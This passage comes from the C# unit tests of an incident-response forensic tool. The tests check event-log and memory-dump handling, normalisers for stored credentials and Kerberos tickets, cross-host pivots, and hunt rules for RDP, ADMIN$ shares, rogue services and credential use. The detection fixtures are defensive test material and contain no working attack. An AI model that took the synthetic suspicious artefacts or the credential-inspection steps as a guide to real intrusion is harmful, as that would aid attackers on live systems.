                    && string.Equals(fact.Action, "ShareAccessChecked", StringComparison.Ordinal);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool EventLog_blank_time_keeps_fact_with_entities_low_confidence()
        {
            string dir = CreateTempDir("IRCollectEvtBlankTime_");
            try
            {
                string csv = Path.Combine(dir, "Security_filtered.csv");
                WriteEventLogCsv(csv, new[]
                {
                    BuildEventLogRow(
                        "",   // blank / unparseable TimeCreated
                        "4624",
                        "Microsoft-Windows-Security-Auditing",
                        "An account was successfully logged on.",
                        "TargetUserName=alice | IpAddress=10.0.0.7 | LogonType=3")
                });

                List<Fact> facts = EventLogNormalizer.ToFacts(csv, "Security");
                if (facts.Count != 1) return false; // must NOT be dropped
                Fact fact = facts[0];
                return HasEntity(fact, "User", "alice")
                    && HasEntity(fact, "RemoteIP", "10.0.0.7")
                    && fact.Time == DateTime.MinValue
                    && string.Equals(fact.TimeConfidence, FactTimeMetadata.LowConfidence, StringComparison.Ordinal)
                    && fact.FallbackUsed
                    && (fact.ParserNote ?? "").IndexOf("TimeCreated missing", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryHandoff_resolve_acquire_and_analyze_arg_templates()
        {
            return string.Equals(MemoryHandoffHelper.ResolveAcquireArgsTemplate(null, MemoryHandoffHelper.AcquirePresetWinPmemO), "-o \"{OutputPath}\"", StringComparison.Ordinal)
                && string.Equals(MemoryHandoffHelper.ResolveAcquireArgsTemplate(" /Q ", MemoryHandoffHelper.AcquirePresetQuotedOutput), "\"{OutputPath}\" /Q", StringComparison.Ordinal)
                && string.Equals(MemoryHandoffHelper.ResolveAcquireArgsTemplate("--slow", MemoryHandoffHelper.AcquirePresetWinPmemO), "-o \"{OutputPath}\" --slow", StringComparison.Ordinal)
                && string.Equals(MemoryHandoffHelper.ResolveAcquireArgsTemplate(null, MemoryHandoffHelper.AcquirePresetWinPmemRaw), "--format raw -o \"{OutputPath}\"", StringComparison.Ordinal)
                && string.Equals(MemoryHandoffHelper.ResolveAcquireArgsTemplate(" /Y {OutputPath} ", MemoryHandoffHelper.AcquirePresetCustom), "/Y {OutputPath}", StringComparison.Ordinal)
                && string.Equals(MemoryHandoffHelper.ResolveAnalyzeArgsTemplate(null, MemoryHandoffHelper.AnalyzePresetDualQuoted), "\"{InputPath}\" \"{OutputDir}\"", StringComparison.Ordinal)
                && string.Equals(MemoryHandoffHelper.ResolveAnalyzeArgsTemplate(null, MemoryHandoffHelper.AnalyzePresetInputOutputFlags), "-i \"{InputPath}\" -o \"{OutputDir}\"", StringComparison.Ordinal)
                && string.Equals(MemoryHandoffHelper.ResolveAnalyzeArgsTemplate(null, MemoryHandoffHelper.AnalyzePresetVolatility3OutputDir), "-f \"{InputPath}\" --output-dir \"{OutputDir}\"", StringComparison.Ordinal)
                && string.Equals(MemoryHandoffHelper.ResolveAnalyzeArgsTemplate("custom {CaseDir}", MemoryHandoffHelper.AnalyzePresetCustom), "custom {CaseDir}", StringComparison.Ordinal)
                && string.Equals(MemoryHandoffHelper.NormalizeAcquireValidationMode("min_size"), MemoryHandoffHelper.AcquireValidationMinSize, StringComparison.Ordinal)
                && string.Equals(MemoryHandoffHelper.NormalizeAnalyzeValidationMode("required_patterns"), MemoryHandoffHelper.AnalyzeValidationRequiredPatterns, StringComparison.Ordinal);
        }

        private static bool MemoryHandoff_finalize_analysis_disk_reconciles_missing_outputs()
        {
            string dir = CreateTempDir("IRCollectMemHandoffFin_");
            try
            {
                var rec = new MemoryAnalysisRecord
                {
                    Status = "complete",
                    Detail = "Analyzer reported success.",
                    OutputDirectoryRelativePath = ArtifactNames.MemoryAnalysisFolder,
                    OutputFiles = new List<string> { ArtifactNames.MemoryAnalysisFolder + "\\missing.txt" },
                    OutputFileCount = 1
                };
                MemoryHandoffHelper.FinalizeAnalysisRecordAgainstDisk(dir, rec);
                return string.Equals(rec.Status, "failed", StringComparison.OrdinalIgnoreCase)
                    && (rec.Detail ?? "").IndexOf("[Reconciled]", StringComparison.OrdinalIgnoreCase) >= 0
                    && (rec.Detail ?? "").IndexOf("output missing", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryCoverage_complete_with_missing_dump_becomes_failed()
        {
            string dir = CreateTempDir("IRCollectMemCoverageComplete_");
            try
            {
                MemoryAcquisitionRecord.SaveToFile(new MemoryAcquisitionRecord
                {
                    Status = "complete",
                    Detail = "External tool reported success.",
                    OutputRelativePath = ArtifactNames.MemoryFolder + "\\memory.raw"
                }, Path.Combine(dir, ArtifactNames.MemoryAcquisitionJson));

                CollectionCoverageStep step = InvokeBuildMemoryAcquisitionCoverageStep(dir, new List<string>());
                if (step == null) return false;
                if (!string.Equals(step.Status, "failed", StringComparison.OrdinalIgnoreCase)) return false;
                if (step.ArtifactsMissing == null || !step.ArtifactsMissing.Contains(ArtifactNames.MemoryFolder + "\\memory.raw")) return false;
                return (step.Detail ?? "").IndexOf("Sidecar reported complete but expected dump is absent", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryCoverage_partial_with_missing_dump_stays_partial()
        {
            string dir = CreateTempDir("IRCollectMemCoveragePartial_");
            try
            {
                MemoryAcquisitionRecord.SaveToFile(new MemoryAcquisitionRecord
                {
                    Status = "partial",
                    Detail = "Tool exited 0 but output file was not found.",
                    OutputRelativePath = ArtifactNames.MemoryFolder + "\\memory.raw"
                }, Path.Combine(dir, ArtifactNames.MemoryAcquisitionJson));

                CollectionCoverageStep step = InvokeBuildMemoryAcquisitionCoverageStep(dir, new List<string>());
                if (step == null) return false;
                if (!string.Equals(step.Status, "partial", StringComparison.OrdinalIgnoreCase)) return false;
                return (step.Detail ?? "").IndexOf("Expected dump absent on disk", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryAnalysisOutputDir_default_folder_allowed()
        {
            string dir = CreateTempDir("IRCollectMemAnalysisDirDefault_");
            try
            {
                string dumpDir = Path.Combine(dir, ArtifactNames.MemoryFolder);
                Directory.CreateDirectory(dumpDir);
                string dumpPath = Path.Combine(dumpDir, "memory.raw");
                File.WriteAllText(dumpPath, "dump", new UTF8Encoding(false));

                string validation = IR_Collect.Collectors.MemoryAnalysisCollector.ValidateAnalysisOutputDirectory(
                    dir,
                    Path.Combine(dir, ArtifactNames.MemoryAnalysisFolder),
                    dumpPath);

                return string.IsNullOrEmpty(validation);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryAnalysisOutputDir_case_root_rejected()
        {
            string dir = CreateTempDir("IRCollectMemAnalysisDirRoot_");
            try
            {
                string dumpDir = Path.Combine(dir, ArtifactNames.MemoryFolder);
                Directory.CreateDirectory(dumpDir);
                string dumpPath = Path.Combine(dumpDir, "memory.raw");
                File.WriteAllText(dumpPath, "dump", new UTF8Encoding(false));

                string validation = IR_Collect.Collectors.MemoryAnalysisCollector.ValidateAnalysisOutputDirectory(dir, dir, dumpPath);
                return !string.IsNullOrEmpty(validation) &&
                    validation.IndexOf("case root", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryAnalysisOutputDir_reserved_evidence_dir_rejected()
        {
            string dir = CreateTempDir("IRCollectMemAnalysisDirReserved_");
            try
            {
                string dumpDir = Path.Combine(dir, ArtifactNames.MemoryFolder);
                Directory.CreateDirectory(dumpDir);
                string dumpPath = Path.Combine(dumpDir, "memory.raw");
                File.WriteAllText(dumpPath, "dump", new UTF8Encoding(false));

                string validation = IR_Collect.Collectors.MemoryAnalysisCollector.ValidateAnalysisOutputDirectory(
                    dir,
                    Path.Combine(dir, "EventLogs"),
                    dumpPath);

                return !string.IsNullOrEmpty(validation) &&
                    validation.IndexOf("reserved evidence directory", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryAnalysisCoverage_complete_with_outputs_is_complete()
        {
            string dir = CreateTempDir("IRCollectMemAnalysisComplete_");
            try
            {
                string outputDir = Path.Combine(dir, ArtifactNames.MemoryAnalysisFolder);
                Directory.CreateDirectory(outputDir);
                File.WriteAllText(Path.Combine(outputDir, "pslist.json"), "{ }", new UTF8Encoding(false));
                MemoryAnalysisRecord.SaveToFile(new MemoryAnalysisRecord
                {
                    Status = "complete",
                    Detail = "Analyzer reported success.",
                    OutputDirectoryRelativePath = ArtifactNames.MemoryAnalysisFolder,
                    OutputFiles = new List<string> { ArtifactNames.MemoryAnalysisFolder + "\\pslist.json" },
                    OutputFileCount = 1,
                    OutputTotalBytes = 3
                }, Path.Combine(dir, ArtifactNames.MemoryAnalysisJson));

                CollectionCoverageStep step = InvokeBuildMemoryAnalysisCoverageStep(dir, new List<string>());
                return step != null
                    && string.Equals(step.Status, "complete", StringComparison.OrdinalIgnoreCase)
                    && step.ArtifactsPresent != null
                    && step.ArtifactsPresent.Any(v => string.Equals(v, ArtifactNames.MemoryAnalysisFolder + "\\pslist.json", StringComparison.OrdinalIgnoreCase));
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool EventLogCoverage_label_mismatch_is_partial()
        {
            string dir = CreateTempDir("IRCollectEventCoverageParity_");
            try
            {
                string logsDir = Path.Combine(dir, "EventLogs");
                Directory.CreateDirectory(logsDir);
                File.WriteAllText(Path.Combine(logsDir, "Security.evtx"), "raw", new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(logsDir, "System.evtx"), "raw", new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(logsDir, "Security_filtered.csv"), "TimeCreated,EventId\r\n", new UTF8Encoding(false));

                CollectionCoverageStep step = InvokeBuildEventLogCoverageStep(dir, new List<string>());
                return step != null
                    && string.Equals(step.Status, "partial", StringComparison.OrdinalIgnoreCase)
                    && step.ArtifactsMissing != null
                    && step.ArtifactsMissing.Any(v => string.Equals(v, Path.Combine("EventLogs", "System_filtered.csv"), StringComparison.OrdinalIgnoreCase))
                    && (step.Detail ?? "").IndexOf("missing filtered CSV for: System", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool ExecutionArtifactsCoverage_failed_with_present_artifact_stays_failed()
        {
            string dir = CreateTempDir("IRCollectExecCoverageFailed_");
            try
            {
                File.WriteAllText(Path.Combine(dir, ArtifactNames.BitsJobsCsv), "DisplayName,OwnerAccount\r\n", new UTF8Encoding(false));

                CollectionCoverageStep step = InvokeBuildExecutionArtifactsCoverageStep(dir, new List<string> { "Execution Artifacts" });
                return step != null &&
                    string.Equals(step.Status, "failed", StringComparison.OrdinalIgnoreCase) &&
                    step.ArtifactsPresent != null &&
                    step.ArtifactsPresent.Any(v => string.Equals(v, ArtifactNames.BitsJobsCsv, StringComparison.OrdinalIgnoreCase));
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool CollectionCoverage_failed_step_with_present_artifact_makes_overall_failed()
        {
            string dir = CreateTempDir("IRCollectCoverageFailedOverall_");
            try
            {
                File.WriteAllText(Path.Combine(dir, ArtifactNames.BitsJobsCsv), "DisplayName,OwnerAccount\r\n", new UTF8Encoding(false));

                CollectionCoverageReport report = InvokeBuildCollectionCoverageReport(
                    dir,
                    "CaseExecFailed",
                    new List<string> { "Execution Artifacts" },
                    CollectionModeProfileHelper.Standard);

                CollectionCoverageStep step = report != null && report.Steps != null
                    ? report.Steps.FirstOrDefault(s => s != null && string.Equals(s.Step, "Execution Artifacts", StringComparison.OrdinalIgnoreCase))
                    : null;

                return report != null &&
                    string.Equals(report.OverallStatus, "failed", StringComparison.OrdinalIgnoreCase) &&
                    report.FailedSteps > 0 &&
                    step != null &&
                    string.Equals(step.Status, "failed", StringComparison.OrdinalIgnoreCase);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool CollectionCoverage_missing_steps_make_overall_partial()
        {
            string dir = CreateTempDir("IRCollectCoverageOverall_");
            try
            {
                File.WriteAllText(Path.Combine(dir, ArtifactNames.SystemInfoTxt), "ok", new UTF8Encoding(false));
                CollectionCoverageReport report = InvokeBuildCollectionCoverageReport(dir, "CaseA", new List<string>(), CollectionModeProfileHelper.Standard);
                return report != null &&
                    string.Equals(report.OverallStatus, "partial", StringComparison.OrdinalIgnoreCase) &&
                    report.MissingSteps > 0 &&
                    string.Equals(report.CollectionModeProfile, CollectionModeProfileHelper.Standard, StringComparison.Ordinal);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool CollectionResult_coverage_failed_step_sets_has_errors()
        {
            var result = new Collector.CollectionResult
            {
                FailedSteps = new List<string>(),
                CoverageReport = new CollectionCoverageReport
                {
                    OverallStatus = "failed",
                    Steps = new List<CollectionCoverageStep>
                    {
                        new CollectionCoverageStep { Step = "Memory analysis handoff", Status = "failed", Detail = "coverage downgrade" }
                    }
                }
            };

            return result.HasErrors &&
                string.Equals(result.BuildFailureSummary(), "Memory analysis handoff", StringComparison.OrdinalIgnoreCase);
        }

        private static bool MemoryAnalysisCoverage_complete_without_outputs_becomes_failed()
        {
            string dir = CreateTempDir("IRCollectMemAnalysisMissing_");
            try
            {
                MemoryAnalysisRecord.SaveToFile(new MemoryAnalysisRecord
                {
                    Status = "complete",
                    Detail = "Analyzer reported success.",
                    OutputDirectoryRelativePath = ArtifactNames.MemoryAnalysisFolder,
                    OutputFiles = new List<string>(),
                    OutputFileCount = 0
                }, Path.Combine(dir, ArtifactNames.MemoryAnalysisJson));

                CollectionCoverageStep step = InvokeBuildMemoryAnalysisCoverageStep(dir, new List<string>());
                return step != null
                    && string.Equals(step.Status, "failed", StringComparison.OrdinalIgnoreCase)
                    && (step.Detail ?? "").IndexOf("analysis outputs are absent", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryAcquisitionNormalizer_ToFacts_emits_summary_and_output_facts()
        {
            string dir = CreateTempDir("IRCollectMemNormA_");
            try
            {
                string jsonPath = Path.Combine(dir, ArtifactNames.MemoryAcquisitionJson);
                MemoryAcquisitionRecord.SaveToFile(new MemoryAcquisitionRecord
                {
                    Status = "complete",
                    Detail = "Capture completed.",
                    ArgsPreset = MemoryHandoffHelper.AcquirePresetWinPmemRaw,
                    OutputRelativePath = ArtifactNames.MemoryFolder + "\\memory.raw",
                    OutputFileSizeBytes = 4096,
                    OutputSha256 = "ABCDEF0123456789",
                    CollectorUser = @"DOMAIN\alice",
                    ValidationStatus = "passed",
                    DiagnosticCategory = "success",
                    EndedAtUtc = "2026-04-08T12:00:00Z"
                }, jsonPath);

                var facts = MemoryAcquisitionNormalizer.ToFacts(jsonPath);
                if (facts == null || facts.Count != 2)
                    return false;
                return facts.Any(f => string.Equals(f.Action, "MemoryAcquisitionComplete", StringComparison.Ordinal)) &&
                    facts.Any(f => string.Equals(f.Action, MemoryAcquisitionNormalizer.ActionOutputObserved, StringComparison.Ordinal) &&
                                   HasEntity(f, "Path", ArtifactNames.MemoryFolder + "\\memory.raw") &&
                                   HasEntity(f, "Hash", "ABCDEF0123456789"));
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryAnalysisNormalizer_ToFacts_emits_summary_and_output_facts()
        {
            string dir = CreateTempDir("IRCollectMemNormB_");
            try
            {
                string jsonPath = Path.Combine(dir, ArtifactNames.MemoryAnalysisJson);
                MemoryAnalysisRecord.SaveToFile(new MemoryAnalysisRecord
                {
                    Status = "partial",
                    Detail = "Analyzer produced output but one validation pattern was missing.",
                    ArgsPreset = MemoryHandoffHelper.AnalyzePresetVolatility3OutputDir,
                    InputRelativePath = ArtifactNames.MemoryFolder + "\\memory.raw",
                    OutputDirectoryRelativePath = ArtifactNames.MemoryAnalysisFolder,
                    OutputFiles = new List<string> { ArtifactNames.MemoryAnalysisFolder + "\\pslist.json" },
                    OutputFileCount = 1,
                    OutputTotalBytes = 2048,
                    CollectorUser = @"DOMAIN\bob",
                    ValidationStatus = "failed",
                    MissingOutputPatterns = new List<string> { "handles*.json" },
                    DiagnosticCategory = "output_validation_failed",
                    EndedAtUtc = "2026-04-08T12:05:00Z"
                }, jsonPath);

                var facts = MemoryAnalysisNormalizer.ToFacts(jsonPath);
                if (facts == null || facts.Count != 2)
                    return false;
                return facts.Any(f => string.Equals(f.Action, "MemoryAnalysisPartial", StringComparison.Ordinal) &&
                                      HasEntity(f, "InputPath", ArtifactNames.MemoryFolder + "\\memory.raw")) &&
                    facts.Any(f => string.Equals(f.Action, MemoryAnalysisNormalizer.ActionOutputObserved, StringComparison.Ordinal) &&
                                   HasEntity(f, "Path", ArtifactNames.MemoryAnalysisFolder + "\\pslist.json"));
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool ServiceNormalizer_ToFacts_maps_service_name_and_path()
        {
            string dir = CreateTempDir("IRCollectSvcNorm_");
            try
            {
                string csvPath = Path.Combine(dir, ArtifactNames.ServicesCsv);
                File.WriteAllText(csvPath,
                    "Node,DisplayName,Name,PathName,StartMode,State\n" +
                    "HOST01,Updater Service,UpdaterSvc,\"C:\\Users\\Public\\svc.exe -service\",Auto,Running\n",
                    new UTF8Encoding(false));

                var facts = ServiceNormalizer.ToFacts(csvPath);
                if (facts == null || facts.Count != 1)
                    return false;

                Fact f = facts[0];
                return string.Equals(f.Source, ServiceNormalizer.SourceName, StringComparison.Ordinal) &&
                    string.Equals(f.Action, ServiceNormalizer.ActionServiceConfigurationObserved, StringComparison.Ordinal) &&
                    HasEntity(f, "ServiceName", "UpdaterSvc") &&
                    HasEntity(f, "Path", @"C:\Users\Public\svc.exe -service") &&
                    HasEntity(f, "Path", @"C:\Users\Public\svc.exe");
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool StoredCredentialNormalizer_ToFacts_maps_target_user_server()
        {
            string dir = CreateTempDir("IRCollectCredNorm_");
            try
            {
                string path = Path.Combine(dir, ArtifactNames.StoredCredentialsTxt);
                File.WriteAllText(path,
                    "ObservedAtUtc: 2026-04-09T01:02:03Z\n" +
                    "Currently stored credentials:\n\n" +
                    "    Target: Domain:target=TERMSRV/FILE01\n" +
                    "    Type: Domain Password\n" +
                    "    User: CONTOSO\\\\alice\n",
                    new UTF8Encoding(false));

                var facts = StoredCredentialNormalizer.ToFacts(path);
                if (facts == null || facts.Count != 1)
                    return false;

                Fact f = facts[0];
                return string.Equals(f.Source, StoredCredentialNormalizer.SourceName, StringComparison.Ordinal) &&
                    string.Equals(f.Action, StoredCredentialNormalizer.ActionStoredCredentialObserved, StringComparison.Ordinal) &&
                    HasEntity(f, "User", @"CONTOSO\\alice") &&
                    HasEntity(f, "CredentialTarget", "Domain:target=TERMSRV/FILE01") &&
                    HasEntity(f, "TargetServer", "FILE01") &&
                    HasEntity(f, "Workstation", "FILE01");
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool KerberosTicketCacheNormalizer_ToFacts_maps_ticket_entities_and_time()
        {
            string dir = CreateTempDir("IRCollectKerbNorm_");
            try
            {
                string path = Path.Combine(dir, ArtifactNames.KerberosTicketsTxt);
                File.WriteAllText(path,
                    "ObservedAtUtc: 2026-04-09T01:02:03Z\n" +
                    "Current LogonId is 0:0x3e7\n\n" +
                    "Cached Tickets: (1)\n\n" +
                    "#0>     Client: alice @ CONTOSO.LOCAL\n" +
                    "        Server: cifs/FILE01.contoso.local @ CONTOSO.LOCAL\n" +
                    "        KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96\n" +
                    "        Ticket Flags: 0x40e10000 -> forwardable renewable\n" +
                    "        Start Time: 4/9/2026 8:36:31 (local)\n" +
                    "        End Time:   4/9/2026 18:36:31 (local)\n" +
                    "        Renew Time: 4/16/2026 8:36:31 (local)\n" +
                    "        Kdc Called: dc01.contoso.local\n",
                    new UTF8Encoding(false));

                var facts = KerberosTicketCacheNormalizer.ToFacts(path);
                if (facts == null || facts.Count != 1)
                    return false;

                Fact f = facts[0];
                return string.Equals(f.Source, KerberosTicketCacheNormalizer.SourceName, StringComparison.Ordinal) &&
                    string.Equals(f.Action, KerberosTicketCacheNormalizer.ActionKerberosTicketCached, StringComparison.Ordinal) &&
                    HasEntity(f, "User", "alice") &&
                    HasEntity(f, "ServiceName", "cifs/FILE01.contoso.local @ CONTOSO.LOCAL") &&
                    HasEntity(f, "TargetServer", "FILE01.contoso.local") &&
                    HasEntity(f, "Workstation", "FILE01.contoso.local") &&
                    f.Time.Year >= 2026;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool SharedEntityPivot_finds_cross_host_path()
        {
            DateTime t1 = new DateTime(2026, 4, 8, 10, 0, 0, DateTimeKind.Utc);
            DateTime t2 = t1.AddMinutes(5);
            CaseData hostA = CreateSyntheticCase("HostA", CreateFact("A1", t1, "EventLog:Security", "ProcessCreated", "Path", @"C:\Temp\bad.exe", "User", @"CONTOSO\alice"));
            CaseData hostB = CreateSyntheticCase("HostB", CreateFact("B1", t2, "EventLog:Security", "ProcessCreated", "Path", @"C:\Temp\bad.exe", "User", @"CONTOSO\alice"));

            SharedEntityPivotResult result = SharedEntityPivotBuilder.Build(new[] { hostA, hostB }, "Path", "bad.exe", new SharedEntityPivotOptions { MaxResults = 10 });
            if (result == null || result.Items == null || result.Items.Count != 1) return false;

            SharedEntityPivotItem item = result.Items[0];
            return item.Hosts.Count == 2
                && item.FactCount == 2
                && string.Equals(item.DisplayValue, @"C:\Temp\bad.exe", StringComparison.OrdinalIgnoreCase);
        }

        private static bool RelatedEntityPivot_returns_seed_neighbors()
        {
            DateTime t1 = new DateTime(2026, 4, 8, 10, 0, 0, DateTimeKind.Utc);
            DateTime t2 = t1.AddMinutes(5);
            CaseData hostA = CreateSyntheticCase("HostA", CreateFact("A1", t1, "EventLog:Security", "ProcessCreated", "Path", @"C:\Temp\bad.exe", "User", @"CONTOSO\alice", "RemoteIP", "10.0.0.5"));
            CaseData hostB = CreateSyntheticCase("HostB", CreateFact("B1", t2, "EventLog:Security", "ProcessCreated", "Path", @"C:\Temp\bad.exe", "User", @"CONTOSO\alice", "RemoteIP", "10.0.0.5"));

            List<RelatedEntityPivotItem> items = SharedEntityPivotBuilder.BuildRelatedEntities(
                new[] { hostA, hostB },
                "Path",
                @"C:\Temp\bad.exe",
                new SharedEntityPivotOptions { MaxResults = 10 });

            if (items == null || items.Count < 2) return false;
            bool hasUser = items.Any(i => string.Equals(i.RelatedType, "User", StringComparison.OrdinalIgnoreCase) &&
                                          string.Equals(i.DisplayValue, @"CONTOSO\alice", StringComparison.OrdinalIgnoreCase) &&
                                          i.Hosts.Count == 2);
            bool hasRemoteIp = items.Any(i => string.Equals(i.RelatedType, "RemoteIP", StringComparison.OrdinalIgnoreCase) &&
                                              string.Equals(i.DisplayValue, "10.0.0.5", StringComparison.OrdinalIgnoreCase) &&
                                              i.Hosts.Count == 2);
            return hasUser && hasRemoteIp;
        }

        private static bool InvestigationGraph_returns_related_edges()
        {
            DateTime t1 = new DateTime(2026, 4, 8, 10, 0, 0, DateTimeKind.Utc);
            DateTime t2 = t1.AddMinutes(5);
            CaseData hostA = CreateSyntheticCase("HostA", CreateFact("A1", t1, "EventLog:Security", "ProcessCreated", "Path", @"C:\Temp\bad.exe", "User", @"CONTOSO\alice", "RemoteIP", "10.0.0.5"));
            CaseData hostB = CreateSyntheticCase("HostB", CreateFact("B1", t2, "EventLog:Security", "ProcessCreated", "Path", @"C:\Temp\bad.exe", "User", @"CONTOSO\alice", "RemoteIP", "10.0.0.5"));

            List<InvestigationGraphEdge> edges = InvestigationGraphBuilder.Build(
                new[] { hostA, hostB },
                "Path",
                @"C:\Temp\bad.exe",
                new SharedEntityPivotOptions { MaxResults = 10 });

            if (edges == null || edges.Count < 2) return false;
            InvestigationGraphEdge userEdge = edges.FirstOrDefault(e =>
                string.Equals(e.RelatedType, "User", StringComparison.OrdinalIgnoreCase) &&
                string.Equals(e.DisplayValue, @"CONTOSO\alice", StringComparison.OrdinalIgnoreCase));
            if (userEdge == null) return false;

            List<SharedEntityFactHit> hits = InvestigationGraphBuilder.BuildEdgeFactHits(
                new[] { hostA, hostB },
                userEdge,
                new SharedEntityPivotOptions { MaxResults = 10 },
                true);

            return userEdge.Hosts.Count == 2 && userEdge.FactCount == 2 && hits.Count == 2;
        }

        private static bool TemporalSharedEntityPivot_groups_same_bucket_across_hosts()
        {
            DateTime t1 = new DateTime(2026, 4, 8, 10, 4, 0, DateTimeKind.Utc);
            DateTime t2 = new DateTime(2026, 4, 8, 10, 12, 0, DateTimeKind.Utc);
            CaseData hostA = CreateSyntheticCase("HostA", CreateFact("A1", t1, "EventLog:Security", "ProcessCreated", "RemoteIP", "10.0.0.5", "Path", @"C:\Temp\bad.exe"));
            CaseData hostB = CreateSyntheticCase("HostB", CreateFact("B1", t2, "EventLog:Security", "ProcessCreated", "RemoteIP", "10.0.0.5", "Path", @"C:\Temp\bad.exe"));

            List<TemporalSharedEntityPivotItem> items = SharedEntityPivotBuilder.BuildTemporalCorrelations(
                new[] { hostA, hostB },
                "RemoteIP",
                "10.0.0.5",
                new SharedEntityPivotOptions { MaxResults = 10, BucketMinutes = 30 });

            if (items == null || items.Count != 1) return false;
            TemporalSharedEntityPivotItem item = items[0];
            return item.Hosts.Count == 2 && item.FactCount == 2 && string.Equals(item.DisplayValue, "10.0.0.5", StringComparison.OrdinalIgnoreCase);
        }

        private static bool GuidedHuntPack_matches_rdp_and_admin_share_rules()
        {
            DateTime t1 = new DateTime(2026, 4, 8, 10, 0, 0, DateTimeKind.Utc);
            DateTime t2 = t1.AddMinutes(2);
            CaseData host = CreateSyntheticCase(
                "HostA",
                CreateFact("GH1", t1, "LogonSession", "RemoteInteractiveSessionObserved", "User", @"CONTOSO\alice", "Workstation", "WS-01"),
                CreateFact("GH2", t2, "ServerConnection", "ServerShareConnectionObserved", "User", @"CONTOSO\alice", "ShareName", "ADMIN$", "RemoteName", "10.10.10.20"));

            GuidedHuntResult result = GuidedHuntPack.Evaluate(host, true);
            if (result == null || !result.Enabled)
                return false;

            bool hasRdp = result.RuleMatches.Any(r =>
                r != null &&
                string.Equals(r.Id, "GH-RDP-001", StringComparison.Ordinal) &&
                string.Equals(r.AttackTechniqueId, "T1021.001", StringComparison.Ordinal) &&
                string.Equals(r.SuggestedHypothesisId, "GH-HYP-RDP", StringComparison.Ordinal));
            bool hasSmb = result.RuleMatches.Any(r =>
                r != null &&
                string.Equals(r.Id, "GH-SMB-001", StringComparison.Ordinal) &&
                string.Equals(r.AttackTechniqueId, "T1021.002", StringComparison.Ordinal) &&
                string.Equals(r.SuggestedHypothesisId, "GH-HYP-SMB", StringComparison.Ordinal));
            bool hasRdpHypothesis = result.HypothesisTemplates.Any(h => h != null && string.Equals(h.Id, "GH-HYP-RDP", StringComparison.Ordinal));
            bool hasSmbHypothesis = result.HypothesisTemplates.Any(h => h != null && string.Equals(h.Id, "GH-HYP-SMB", StringComparison.Ordinal));
            return result.FactCountEvaluated == 2 && hasRdp && hasSmb && hasRdpHypothesis && hasSmbHypothesis;
        }

        private static bool GuidedHuntPack_matches_task_service_and_credential_rules()
        {
            DateTime t1 = new DateTime(2026, 4, 8, 11, 0, 0, DateTimeKind.Utc);
            DateTime t2 = t1.AddMinutes(1);
            DateTime t3 = t1.AddMinutes(2);
            DateTime t4 = t1.AddMinutes(3);
            CaseData host = CreateSyntheticCase(
                "HostB",
                CreateFact("GT1", t1, "ScheduledTask", "Scheduled", "TaskName", @"\BadTask", "Path", @"C:\Users\Public\run.cmd"),
                CreateFact("GS1", t2, "Service", "ServiceConfigurationObserved", "ServiceName", "BadSvc", "Path", @"C:\Users\Public\svc.exe"),
                CreateFact("GC1", t3, "EventLog:Security", "ExplicitCredentialUsed", "TargetUser", @"CONTOSO\alice", "TargetServer", "FILE01"),
                CreateFact("GC2", t4, "ServerConnection", "ServerShareConnectionObserved", "User", @"CONTOSO\alice", "ShareName", "ADMIN$", "RemoteName", "FILE01"));

            host.FactStore.BuildEntityIndex();
            GuidedHuntResult result = GuidedHuntPack.Evaluate(host, true);
            if (result == null || !result.Enabled)
                return false;

            bool hasTask = result.RuleMatches.Any(r => r != null && string.Equals(r.Id, "GH-TASK-001", StringComparison.Ordinal) && string.Equals(r.AttackTechniqueId, "T1053.005", StringComparison.Ordinal));
            bool hasService = result.RuleMatches.Any(r => r != null && string.Equals(r.Id, "GH-SVC-001", StringComparison.Ordinal) && string.Equals(r.AttackTechniqueId, "T1543.003", StringComparison.Ordinal));
            bool hasCredential = result.RuleMatches.Any(r => r != null && string.Equals(r.Id, "GH-CRED-001", StringComparison.Ordinal) && string.Equals(r.AttackTechniqueId, "T1078", StringComparison.Ordinal));
            bool hasTaskHypothesis = result.HypothesisTemplates.Any(h => h != null && string.Equals(h.Id, "GH-HYP-TASK", StringComparison.Ordinal));
            bool hasServiceHypothesis = result.HypothesisTemplates.Any(h => h != null && string.Equals(h.Id, "GH-HYP-SVC", StringComparison.Ordinal));
            bool hasCredentialHypothesis = result.HypothesisTemplates.Any(h => h != null && string.Equals(h.Id, "GH-HYP-CRED", StringComparison.Ordinal));
            return hasTask && hasService && hasCredential && hasTaskHypothesis && hasServiceHypothesis && hasCredentialHypothesis;
        }

        private static bool GuidedHuntPack_matches_cmdkey_and_klist_artifacts()
        {
            DateTime t1 = new DateTime(2026, 4, 9, 1, 0, 0, DateTimeKind.Utc);
            DateTime t2 = t1.AddMinutes(1);
            DateTime t3 = t1.AddMinutes(2);
            CaseData host = CreateSyntheticCase(
                "HostC",
